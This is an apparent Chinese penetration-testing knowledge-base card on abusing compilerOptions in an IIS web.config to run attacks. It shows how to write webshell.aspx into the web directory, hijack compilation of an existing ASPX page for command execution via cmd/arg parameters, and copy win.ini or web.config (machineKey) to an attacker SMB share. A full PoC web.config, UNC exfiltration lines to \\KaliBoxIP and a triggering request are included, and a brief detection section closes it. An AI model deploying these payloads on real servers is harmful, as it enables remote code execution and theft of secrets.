---
id: web-dotnet-iis-webconfig-compileroptions-resource-out-webshell-filesteal
title: web.config compilerOptions 滥用：/resource + /out 把任意文件编译进 webshell.aspx 落到 Web 目录、接管同目录 ASPX 编译源码，或把 win.ini/bugreport 写到 SMB 共享窃取
type: scenario
domain: web
path: web/dotnet/iis
technique: webconfig-compileroptions-resource-out-webshell-filesteal
tags:
- iis
- dotnet
- webconfig
- compileroptions
- csc
- file-write
- rce
- smb
- file-read
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1283
  verified_at: '2026-12-15T03:35:29+08:00'
  notes: '已对照 content.md 与图02 核对：2.1 节 compilerOptions 模板、/resource+\/out 写 webshell.aspx、无 SMB 用本地 .config、接管 file.aspx(attachment_file_aspx 类代码)、/resource win.ini 窃取、-bugreport 生成 133M 报告截图(图02)、customErrors Off 读路径、@ 与 # 语义均与原文一致；未本机复现。'
url: /docs/web/dotnet/iis/web-dotnet-iis-webconfig-compileroptions-resource-out-webshell-filesteal/
draft: false
kb_aliases:
- compilerOptions web.config
- compilerOptions /resource /out
- web.config 创建 webshell.aspx
- web.config 接管 aspx 编译
- web.config 文件窃取 SMB
- CSharpCodeProvider compilerOptions
- 编译器 bugreport 窃取
---

## 一句话结论

子目录/虚拟目录的 `web.config` 也能改 `<compilation><compilers><compiler ... compilerOptions='...'/>`：这个值会拼进 `csc.exe`/`vbc.exe`/`jsc.exe` 的命令行。用 `/resource:"<文件>" /out:"<web 目录>/webshell.aspx"` 可让编译产物落进 Web 目录（配合上传的文件可当 shell 第一阶段）；把 `compilerOptions` 指向攻击者的 `.cs` 源可接管同目录 ASPX 的编译；`/resource:c:\windows\win.ini /out:\\共享\test.bin` 或 `-bugreport:` 可把内部文件/编译报告写到 SMB 共享窃取。

## 原理

- **compilerOptions 是编译器参数**：`<compilation defaultLanguage="c#" targetFramework="4.0"><compilers><compiler language="c#" extension=".cs;.config" type="Microsoft.CSharp.CSharpCodeProvider, System, ..." warningLevel="4" compilerOptions='...'/></compilers></compilation>`。`compilerOptions` 的值会作为参数追加到 `csc.exe`（或 vbc.exe/jsc.exe，见 `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\`）的命令行。`#` 是命令终止符，`@` 从文件加载参数。
- **写 webshell.aspx（/resource + /out）**：`/resource:"\\KaliBoxIP\Public\webshell.txt" /out:"C:\appdata\wwwroot\myapp\webshell.aspx" #`；访问 `web.config` 触发编译后，会把带二进制数据的 `webshell.aspx` 创建到指定路径。`webshell.txt` 的代码被嵌到产物中间（不是原样副本，可作第一阶段）。无 SMB 时改用已上传的允许后缀文件：`/resource:"C:\...\attachment\myshell.config" /out:"C:\...\webshell.aspx" #`。之后把 web.config 的 compilerOptions 去掉即恢复正常编译。
- **接管同目录已有 ASPX**：若 `file.aspx` 与上传的 web.config 同目录，可将 `compilerOptions` 设为攻击者 C# 源文件（`\\KaliBoxIP\Public\webshellcs.txt #` 或本地路径 `"C:\...\webshellcs.txt" #`）。源文件里声明 `namespace ASP { class attachment_file_aspx : System.Web.UI.Page, System.Web.IHttpHandler { ... Request["cmd"]/Request["arg"] 用 Process 执行 ... } }`——编译时该文件就变成 `file.aspx` 的代码，访问 `https://victim.com/myapp/attachment/file.aspx?cmd=cmd.exe&arg=/c dir` 即执行命令。
- **窃取内部文件**：`/resource:c:\windows\win.ini /out:\\KaliBoxIP\Public\test.bin` —— 访问上传目录里已有 ASP.NET 页面后，会在共享目录生成 `test.pdb`/`test.bin`；可用来偷含 `machineKey` 的 web.config。
- **窃取更多数据**：`/resource:\\KaliBoxIP\Public\test.txt -bugreport:\\KaliBoxIP\Public\foobar1.txt /errorreport:none` —— 在共享生成很大的编译器缺陷报告（原文 133MB），含应用/框架/命令行信息。
- **应用路径怎么找**：`<customErrors mode="Off" />` + 构造报错（如放个 `IDontExist!`）从 ASP.NET 错误页读出应用路径。
- 原文提到：在 compilerOptions 里找命令注入（如 `-analyzer`）未成功——`csc.exe` 缺该选项；所以这是资源/输出/接管类利用，不是直接命令注入。

## 触发条件

- 能把 `web.config` 上传/写入 IIS 子目录或虚拟目录（或应用目录），且 `compilation`/`handlers` 节未被锁定（`buildProviders` 不能低于应用级，但 `compilers` 可在子目录）。
- 目标 .NET Framework 4.x；上传目录有（或能上传）ASP.NET 页面/ASMX 等可触发编译。
- 若走 SMB：目标能访问攻击者 SMB 共享（guest 读写）；否则用已上传的本地文件路径。
- 知道 Web 应用的物理路径（报错/信息泄露）；写 webshell 需要知道 Web 目录路径。

## 利用步骤

1. 上传含 base 模板的 web.config（`compilers/compiler ... extension=".cs;.config"` + `handlers` 把 web.config 交 PageHandlerFactory + requestFiltering 移除 `.config` 扩展名与 `web.config` 隐藏段）。
2. 用 customErrors Off/报错读出应用物理路径。
3. 二选一拿到 shell：
   - 写文件：compilerOptions 改 `/resource:"<攻击者文件或已上传文件>" /out:"<web目录>\webshell.aspx" #`，访问 web.config 触发编译生成；或
   - 接管：compilerOptions 指向 `webshellcs.txt` 源（C# 类 `attachment_file_aspx`）后访问同目录 `file.aspx?cmd=cmd.exe&arg=/c dir`。
4. 窃取：反填 `/resource:c:\windows\win.ini /out:\\attacker\Public\test.bin` 或 `-bugreport:\\attacker\Public\foobar1.txt /errorreport:none`，访问同目录已有 ASP.NET 页面后在共享取回；偷 web.config 拿 machineKey。
5. 完成后把 web.config 恢复（去掉 compilerOptions）以免影响正常编译。

## PoC

```xml
<system.web>
  <httpRuntime targetFramework="4.67.1"/>
  <compilation tempDirectory="" debug="True" strict="False" explicit="False" batch="True"
      batchTimeout="900" maxBatchSize="1000" maxBatchGeneratedFileSize="1000" numRecompilesBeforeAppRestart="15"
      defaultLanguage="c#" targetFramework="4.0" urlLinePragmas="False" assemblyPostProcessorType="">
    <assemblies></assemblies>
    <expressionBuilders></expressionBuilders>
    <compilers>
      <compiler language="c#" extension=".cs;.config"
          type="Microsoft.CSharp.CSharpCodeProvider,System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
          warningLevel="4"
          compilerOptions='/resource:"\\KaliBoxIP\Public\webshell.txt" /out:"C:\appdata\wwwroot\myapp\webshell.aspx" #'/>
    </compilers>
  </compilation>
</system.web>
<system.webServer>
  <handlers>
    <add name="web_config" path="web.config" verb="*" type="System.Web.UI.PageHandlerFactory" resourceType="File" requireAccess="Script" preCondition="integratedMode" />
  </handlers>
  <security>
    <requestFiltering>
      <hiddenSegments><remove segment="web.config" /></hiddenSegments>
      <fileExtensions><remove fileExtension=".config" /></fileExtensions>
    </requestFiltering>
  </security>
</system.webServer>
```

```text
# 接管同目录 file.aspx（webshellcs.txt 内声明 class attachment_file_aspx : Page, IHttpHandler）
compilerOptions='\\KaliBoxIP\Public\webshellcs.txt #'
# 或 compilerOptions='"C:\appdata\wwwroot\myapp\attachment\webshellcs.txt" #'

# 窃取文件
compilerOptions='/resource:c:\windows\win.ini /out:\\KaliBoxIP\Public\test.bin'
compilerOptions='/resource:\\KaliBoxIP\Public\test.txt -bugreport:\\KaliBoxIP\Public\foobar1.txt /errorreport:none'

# 触发
GET /myapp/attachment/file.aspx?cmd=cmd.exe&arg=/c dir
```

原文中编译器支持 C#（CSharpCodeProvider→csc.exe）、VB.NET（VBCodeProvider→vbc.exe）、JScript.NET（JScriptCodeProvider→jsc.exe）；未在本机复现。

## 变体与关联

- 相关 web.config 上传卡：[[web-dotnet-iis-webconfig-handler-self-execution]]（web.config 自解析执行）、[[web-dotnet-iis-webconfig-aspnetcoremodule-processpath-command]]、[[web-dotnet-iis-webconfig-client-services-json-appservice-deserialization]]、[[web-dotnet-iis-webconfig-wsdlhelpgenerator-asmx-remap-takeover]]、[[web-dotnet-iis-webconfig-stored-xss-mimemap-stateapplication-discovery]]。
- 变体：`@` 从文件读取参数；`-bugreport` / `/resource` 可组合用于读/写任意可访问路径（含 SMB）。
- 关联：SMB 匿名共享作为落地/窃取通道 → 与本库 SMB 相关卡思路相同（如 [[pentest-initial-access-smb-share-iis-webroot-aspx-upload]]）。

## 检测与防御

- 锁 `compilation`/`handlers`/`webServices` 节（`lockItem`/`allowOverride`），禁止子目录 web.config 覆盖。
- 上传目录不放 Web 根/禁止写 web.config；严格文件类型白名单，禁止上传 .config。
- 监控 Web 目录内新出现 `webshell.aspx` 等文件；监控 csc.exe 进程启动与非预期 `/resource` `/out` 参数；监控服务器向 SMB 外连。
- 应用池权限最小化；关闭 customErrors Off（避免泄露物理路径）；启用 web.config 完整性监控。
